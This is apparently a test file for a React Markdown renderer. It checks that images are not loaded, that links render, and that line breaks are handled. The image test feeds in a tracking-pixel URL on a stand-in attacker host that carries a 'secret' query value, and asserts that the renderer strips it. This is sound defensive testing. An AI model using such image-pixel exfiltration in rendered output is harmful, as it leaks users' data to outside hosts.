import { expect, test } from "bun:test";

import { renderToStaticMarkup } from "react-dom/server";

import { Markdown } from "./markdown";

const render = (markdown: string) => renderToStaticMarkup(<Markdown>{markdown}</Markdown>);

test("a Markdown image is not loaded: the viewer sees its alt text, never an img tag", () => {
  const html = render("Look: ![a chart](https://attacker.example/pixel.png?d=secret)");

  expect(html).not.toContain("<img");
  expect(html).not.toContain("attacker.example");
  expect(html).toContain("a chart");
});

test("links and text still render", () => {
  expect(render("[docs](https://bun.sh)")).toContain('href="https://bun.sh"');
});

test("a single line break in a paragraph is kept as one break, so verse is not run together", () => {
  expect(render("Cold wind\nSnow falls")).toContain("Cold wind<br/>");
  expect(render("Cold wind\nSnow falls").match(/<br\/>/g)).toHaveLength(1);
});

test("an explicit hard break is one break, not two", () => {
  expect(render("Cold wind  \nSnow falls").match(/<br\/>/g)).toHaveLength(1);
  expect(render("Cold wind\\\nSnow falls").match(/<br\/>/g)).toHaveLength(1);
});
